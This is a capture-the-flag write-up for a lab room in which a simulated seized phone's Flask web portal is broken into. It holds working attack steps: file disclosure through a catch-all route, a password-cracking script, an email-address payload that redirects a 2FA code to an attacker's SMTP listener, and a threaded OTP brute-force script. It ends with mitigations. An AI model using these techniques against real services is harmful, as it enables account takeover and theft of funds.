# BreachBlocker Unlocker — Writeup

## Introduction and context

This room is part of the Advent of Cyber 2025 Side Quest series and is classified as **Red Team / Hard**. The scenario places us in the shoes of Hopper the Detective, who has to break into Sir BreachBlocker's seized phone, bypass layered authentication, and recover the final key needed to release stolen charity funds.

**Scenario:**
- Sir BreachBlocker's phone has been captured.
- The device runs a Flask-based "Mobile Portal" simulating a phone with a Hopflix streaming app, a Hopsec Bank app, messages, photos, and settings.
- Behind the Hopflix app hides a SQLite database with a user account.
- Behind the banking app hides a second database, an account PIN, and a 2FA flow that sends a one-time code by email.
- The goal is to enumerate the web app, recover source code and databases, crack the password, bypass 2FA, and retrieve three flags.

**Three flags to find:**
1. `CODE_FLAG` — hidden in the application source code.
2. `HOPFLIX_FLAG` — returned after logging into the Hopflix app.
3. `BANK_FLAG` — returned after releasing the charity funds in the bank app.

The room must be unlocked with the key from **AoC '25, Day 21**, and connectivity is provided over THM VPN.

---

## 1. Investigation — step by step

### 1.1. Enumeration

We started with a full TCP port scan:

    nmap -p- --min-rate 1000 -T4 <TARGET_IP> -oN nmap_all.txt

Result:

| Port | State | Service |
|------|-------|---------|
| 22/tcp | open | ssh |
| 25/tcp | open | smtp |
| 8443/tcp | open | https-alt |

A detailed service scan followed:

    nmap -sC -sV -p22,25,8443 <TARGET_IP> -oN nmap_detail.txt

Findings:
- **22/tcp** — OpenSSH 9.6p1 on Ubuntu.
- **25/tcp** — Postfix SMTP. This will become relevant for 2FA interception.
- **8443/tcp** — nginx 1.29.3 serving a Flask application titled *"Mobile Portal"*. The TLS certificate is self-signed.

A quick HTTP probe confirmed the app is live:

    curl -k -I https://<TARGET_IP>:8443
    HTTP/2 200
    server: nginx/1.29.3
    content-type: text/html; charset=utf-8
    content-length: 117357
    content-disposition: inline; filename=index.html

### 1.2. Source code disclosure — `CODE_FLAG`

The Flask application defines a **catch-all route**:

    @app.route('/<path:path>')
    def serve_static(path):
        return send_from_directory('.', path)

This route serves any file from the application's working directory without validation. We used it to download the backend, the frontend, and the databases:

    curl -k https://<TARGET_IP>:8443/main.py -o main.py
    curl -k https://<TARGET_IP>:8443/main.js -o main.js

Inspecting `main.py`, we found a comment on line 29:

    #CODE_FLAG = THM{*********_******}

**Answer (1.1):** the first flag was hidden in a comment inside `main.py`, directly accessible thanks to the catch-all route.

The file also disclosed critical paths:

    connection  = sqlite3.connect("/hopflix-874297.db")
    connection2 = sqlite3.connect("/hopsecbank-12312497.db")

    HOPFLIX_FLAG    = os.getenv('HOPFLIX_FLAG')
    BANK_ACCOUNT_ID = "hopper"
    BANK_PIN        = os.getenv('BANK_PIN')
    BANK_FLAG       = os.getenv('BANK_FLAG')

    app.secret_key = os.getenv('SECRETKEY')
    aes_key        = bytes(os.getenv('AESKEY'), "utf-8")

So: Hopflix flag, bank flag, secret key, and AES key are all in environment variables — not in the code. Only the `CODE_FLAG` was leaked.

### 1.3. Hopflix database download

Using the same catch-all route, the Hopflix database was retrieved:

    curl -k https://<TARGET_IP>:8443//hopflix-874297.db -o hopflix.db

Double slash was required because the route concatenates the path directly with the working directory. We confirmed the file is a valid SQLite database:

    file hopflix.db
    hopflix.db: SQLite 3.x database
    head -c 16 hopflix.db | xxd
    00000000: 5351 4c69 7465 2066 6f72 6d61 7420 3300  SQLite format 3.

The schema:

    CREATE TABLE users (email text, full_name text, password_hash text);

The single row:

| email | full_name | password_hash length |
|-------|-----------|----------------------|
| sbreachblocker@easterbunnies.thm | Sir BreachBlocker | 480 hex chars |

480 / 40 = **12 characters**. The password is 12 characters long.

### 1.4. Password cracking

The hashing logic in `main.py`:

    def hopper_hash(s):
        res = s
        for i in range(5000):
            res = hashlib.sha1(res.encode()).hexdigest()
        return res

And the validation logic:

    for ch in pwd:
        ch_hash = hopper_hash(ch)
        if ch_hash != phash[:40]:
            return jsonify({'valid':False, 'error':'Incorrect Password'})
        phash = phash[40:]

Two observations:

1. **Each character is hashed individually.** The password is not hashed as a whole string — every character produces its own 40-char SHA1 hash. This means each character can be cracked independently.
2. **The stated iteration count is a lie.** The code says `range(5000)`, but the data in the database was generated with **1000 iterations**. This mismatch is the key to solving the room.

Cracking script (`crack_hopflix.py`):

    import hashlib, string

    hash_str = open('hopflix_hash.txt').read().strip()

    def hopper_hash(ch, iterations):
        res = ch
        for _ in range(iterations):
            res = hashlib.sha1(res.encode()).hexdigest()
        return res

    charset = string.ascii_letters + string.digits + string.punctuation + ' '

    for iterations in (1000, 5000):
        password = ''
        ok = True
        for i in range(0, len(hash_str), 40):
            block = hash_str[i:i+40]
            found = None
            for c in charset:
                if hopper_hash(c, iterations) == block:
                    found = c
                    break
            if found is None:
                ok = False
                break
            password += found
        if ok:
            print(f"[+] Password with {iterations} iterations: {password}")
            break

Result:

    [+] Password with 1000 iterations: <CRACKED_PASSWORD>

### 1.5. Hopflix login and `HOPFLIX_FLAG`

With the cracked password, we logged in via the API:

    curl -k -c cookies.txt -X POST https://<TARGET_IP>:8443/api/check-credentials \
      -H "Content-Type: application/json" \
      -d '{"email":"sbreachblocker@easterbunnies.thm","password":"<CRACKED_PASSWORD>"}'

Then fetched the "continue watching" section:

    curl -k -b cookies.txt https://<TARGET_IP>:8443/api/get-last-viewed

The response returned:

    {"last_viewed": "THM{********_******_******_*}"}

**Answer (1.2):** the second flag was obtained from `/api/get-last-viewed` after a successful Hopflix login.

### 1.6. Bank login

The banking app uses the same credentials. Login:

    curl -k -c bank_cookies.txt -X POST https://<TARGET_IP>:8443/api/bank-login \
      -H "Content-Type: application/json" \
      -d '{"account_id":"sbreachblocker@easterbunnies.thm","pin":"<CRACKED_PASSWORD>"}'

Response:

    {"requires_2fa":true,"success":true,
     "trusted_emails":["carrotbane@easterbunnies.thm",
                       "malhare@easterbunnies.thm"]}

We now have `bank_authenticated = True` in the Flask session, and a list of trusted emails. A 2FA code must be delivered to one of those addresses.

Important: the code (`BANK_ACCOUNT_ID = "hopper"`) suggests "hopper" as the account ID, but that value is not in the DB. Only the email works.

### 1.7. 2FA bypass — Method 1: Domain Confusion

The email validation logic:

    def validate_email(email):
        if '@' not in email:
            return False
        if any(ord(ch) <= 32 or ord(ch) >=126 or ch in [',', ';'] for ch in email):
            return False
        return True

    def send_otp_email(otp, to_addr):
        if not validate_email(to_addr):
            return -1
        allowed_emails  = session['bank_allowed_emails']
        allowed_domains = session['bank_allowed_domains']
        domain = to_addr.split('@')[-1]
        if domain not in allowed_domains and to_addr not in allowed_emails:
            return -1
        ...
        s = smtplib.SMTP('smtp')
        s.sendmail(from_addr, to_addr, message)

`validate_email` is weak but not the actual problem. The real problem is the **discrepancy** between how `validate_email` parses the domain and how `smtplib` handles the recipient.

`validate_email` takes the part **after the last `@`** and compares it to the allowed domains. If we send:

    carrotbane@[YOUR_TUN0_IP](@easterbunnies.thm

then `to_addr.split('@')[-1]` returns `easterbunnies.thm)` — the check passes. But `smtplib` reads `[YOUR_TUN0_IP]` as an **IP literal** and delivers the OTP to the attacker's machine.

We started a local SMTP listener:

    sudo python3 -m aiosmtpd -n -l 0.0.0.0:25

Then triggered the 2FA send:

    curl -k -b bank_cookies.txt -c bank_cookies.txt -X POST https://<TARGET_IP>:8443/api/send-2fa \
      -H "Content-Type: application/json" \
      -d '{"otp_email":"carrotbane@[YOUR_TUN0_IP](@easterbunnies.thm"}'

The `aiosmtpd` console captured the OTP message. Then we verified it:

    curl -k -b bank_cookies.txt -c bank_cookies.txt -X POST https://<TARGET_IP>:8443/api/verify-2fa \
      -H "Content-Type: application/json" \
      -d '{"code":"<OTP>"}'

Response:

    {"success":true}

### 1.8. 2FA bypass — Method 2: Session Brute-Force

As a fallback, the 6-digit OTP can be brute-forced. The Flask session is **signed but not encrypted** — we can decode it and read `bank_2fa_code`, but we cannot decrypt it without the AES key (which is in an environment variable).

    flask-unsign --decode --cookie "$(grep session bank_cookies.txt | awk '{print $7}')"

Output:

    {'bank_2fa_code': '...', 'bank_2fa_verified': False,
     'bank_allowed_domains': ['easterbunnies.thm'],
     'bank_allowed_emails': ['carrotbane@easterbunnies.thm',
                             'malhare@easterbunnies.thm'],
     'bank_authenticated': True}

Key insight: the server deletes `bank_2fa_code` from the session after a failed attempt, **but the client-side cookie remains unchanged** — we can reuse the original session cookie against the same encrypted OTP.

Brute-force script (`brute_2fa.py`):

    import requests, concurrent.futures, sys
    requests.packages.urllib3.disable_warnings()

    URL_VERIFY  = "https://<TARGET_IP>:8443/api/verify-2fa"
    URL_RELEASE = "https://<TARGET_IP>:8443/api/release-funds"

    SESSION = "<SESSION_COOKIE_VALUE>"
    cookies = {"session": SESSION}

    def check_chunk(start):
        for i in range(start, min(start + 1000, 1000000)):
            code = f"{i:06d}"
            try:
                r = requests.post(URL_VERIFY, json={"code": code},
                                  cookies=cookies, verify=False, timeout=10)
                if r.status_code == 200 and r.json().get("success"):
                    return code, r.cookies.get("session")
            except Exception:
                pass
        return None

    def main():
        with concurrent.futures.ThreadPoolExecutor(max_workers=80) as ex:
            futures = [ex.submit(check_chunk, s) for s in range(0, 1000000, 1000)]
            for f in concurrent.futures.as_completed(futures):
                res = f.result()
                if res:
                    code, new_session = res
                    print(f"[+] OTP found: {code}")
                    r2 = requests.post(URL_RELEASE,
                                       cookies={"session": new_session},
                                       verify=False)
                    print(r2.text)
                    sys.exit(0)
        print("[-] Code not found.")

    if __name__ == "__main__":
        main()

The script found the correct OTP after ~173,000 attempts (about 10 minutes with 80 threads).

### 1.9. Bank flag

With `bank_2fa_verified = True` in the session, we called the release endpoint:

    curl -k -b bank_cookies.txt -X POST https://<TARGET_IP>:8443/api/release-funds

Response:

    {"flag":"THM{*********_*******}"}

**Answer (1.3):** the third flag was obtained from `/api/release-funds`.

---

## 2. Complete answer list

| # | Question | Answer |
|---|----------|--------|
| 1 | CODE_FLAG | retrieved from a comment in `main.py` |
| 2 | HOPFLIX_FLAG | returned by `/api/get-last-viewed` after login |
| 3 | BANK_FLAG | returned by `/api/release-funds` after 2FA bypass |

---

## 3. Attack chain analysis

### 3.1. Attack flow

    1. Reconnaissance — nmap found 22, 25, 8443.
       The app on 8443 is a Flask "Mobile Portal" behind nginx.

    2. Catch-all route abuse — `/<path:path>` served any file
       from the working directory. We downloaded main.py,
       main.js, and the Hopflix SQLite database.

    3. Source code review — main.py leaked the CODE_FLAG in a
       comment, plus paths to both SQLite databases and the
       environment variable names for secret key, AES key,
       Hopflix flag, bank pin, and bank flag.

    4. Hash cracking — the password_hash was 480 chars long,
       which is 12 blocks of 40 chars. Each block corresponds
       to one character of the password, hashed individually
       with SHA1. The code advertises 5000 iterations, but the
       data was generated with 1000 — a mismatch that let us
       brute-force each character independently.

    5. Hopflix login — the cracked password logged us into the
       Hopflix app via `/api/check-credentials` and produced the
       HOPFLIX_FLAG through `/api/get-last-viewed`.

    6. Bank login — same credentials authenticated against
       `/api/bank-login`. The response set `bank_authenticated`
       and returned the list of trusted emails.

    7. 2FA interception (domain confusion) — `validate_email`
       checked only the part after the last `@`, while smtplib
       interpreted the bracketed portion as an IP literal and
       delivered the OTP to the attacker.

    8. Fallback brute-force — the Flask session is signed but
       not encrypted; the client cookie remained unchanged even
       after failed attempts, so the same encrypted OTP could be
       tested repeatedly.

    9. Fund release — once `bank_2fa_verified` was set to True,
       `/api/release-funds` returned the BANK_FLAG.

### 3.2. Why the attack worked — five weaknesses

**Weakness 1 — Catch-all static route without validation.**
`send_from_directory('.', path)` served any file in the working directory, including `main.py`, `main.js`, and both SQLite databases. This turned a minor static file handler into a full source-code and data disclosure.

**Weakness 2 — Stated vs actual hash parameters.**
The code advertises 5000 iterations; the data uses 1000. A defender who follows the code blindly would spend 5× longer cracking. This kind of lie is more dangerous than no documentation at all.

**Weakness 3 — Per-character password hashing.**
Hashing each character individually means a 12-character password can be cracked character by character — 12 × (charset size) attempts, not (charset)^12. It also means the same character always produces the same hash, breaking the fundamental rule that hashes should be unique per password.

**Weakness 4 — Domain confusion in email validation.**
`validate_email` compared `to_addr.split('@')[-1]` against an allowlist, but smtplib parsed `[IP]` as an IP literal. Two different parsers, two different interpretations, one exploitable gap.

**Weakness 5 — Replayable session as 2FA state.**
The Flask session is signed but not encrypted, and the server did not invalidate the client cookie on failure. This allowed the same encrypted OTP to be tested indefinitely with the original cookie.

---

## 4. Mitigations

### 4.1. Mitigation #1 — Remove the catch-all static route
Serve only whitelisted files or use nginx's `try_files`. Source code should never be reachable through the web server.

### 4.2. Mitigation #2 — Keep code and data in sync
If the iteration count must change, migrate the data. Otherwise, derive the iteration count from a single configuration and test it. A mismatch between code and data is worse than no comments at all.

### 4.3. Mitigation #3 — Hash the whole password with a real algorithm
Use `bcrypt`, `argon2id`, or `scrypt` — with a per-user salt and a fixed work factor. Never hash individual characters.

### 4.4. Mitigation #4 — Robust email validation
Reject bracketed IP literals, strip whitespace, and parse the address with a dedicated library (`email.utils.parseaddr`). Do not rely on string splitting.

### 4.5. Mitigation #5 — Server-side 2FA state
Store the 2FA state on the server (Redis or DB) with a short TTL and single-use semantics. Any failed attempt must invalidate the code. The client session should only carry an opaque identifier.

### 4.6. Mitigation #6 — Rate-limit 2FA verification
Even with server-side state, a 6-digit code is only safe if verification is throttled. Add exponential backoff and a lockout after N attempts.

### 4.7. Mitigation #7 — Protect the secret key and AES key
`SECRETKEY` and `AESKEY` must never be guessable or printable. Use a secrets manager. A leaked secret key allows session forgery; a leaked AES key allows OTP decryption.

---

## 5. Key lessons

1. **Catch-all routes are a data leak waiting to happen.** A single `send_from_directory('.', path)` exposes source code, configuration, and databases. Whitelist beats blacklist every time.

2. **Code lies. Verify against data.** The advertised iteration count (5000) did not match reality (1000). Always test assumptions against the actual artifacts.

3. **Per-character hashing is not hashing.** It turns a 12-character password into 12 independent one-character puzzles. Salted password KDFs exist for a reason.

4. **Two parsers, one bug.** `validate_email` and `smtplib` disagreed on what the address meant. Anywhere a string is parsed by more than one component, there is room for confusion.

5. **Client-side state is not trust.** The Flask session is signed but readable. Store 2FA state, codes, and verification flags on the server, not in the cookie.

6. **A 6-digit code without rate-limiting is a 6-digit code in plaintext.** Single-use server-side state plus throttling is mandatory.

7. **Fragmentation of trust.** The bank PIN was the same as the Hopflix password. Reusing credentials across apps turns one weak link into two.

---

## 6. Summary in one sentence

> A catch-all static file route exposed the source code and both SQLite databases; the source disclosed the `CODE_FLAG`, revealed per-character SHA1 hashing with a fake iteration count, and hinted at the bank flow; the Hopflix password was cracked and logged in to yield the `HOPFLIX_FLAG`; the bank login accepted the same credentials and demanded 2FA; the `validate_email`/`smtplib` mismatch allowed OTP interception, and a replayable Flask session allowed 2FA brute-force as a fallback; with `bank_2fa_verified` set, `/api/release-funds` returned the `BANK_FLAG`.

**Flags (values withheld intentionally):**
- `CODE_FLAG` — from `main.py`
- `HOPFLIX_FLAG` — from `/api/get-last-viewed`
- `BANK_FLAG` — from `/api/release-funds`
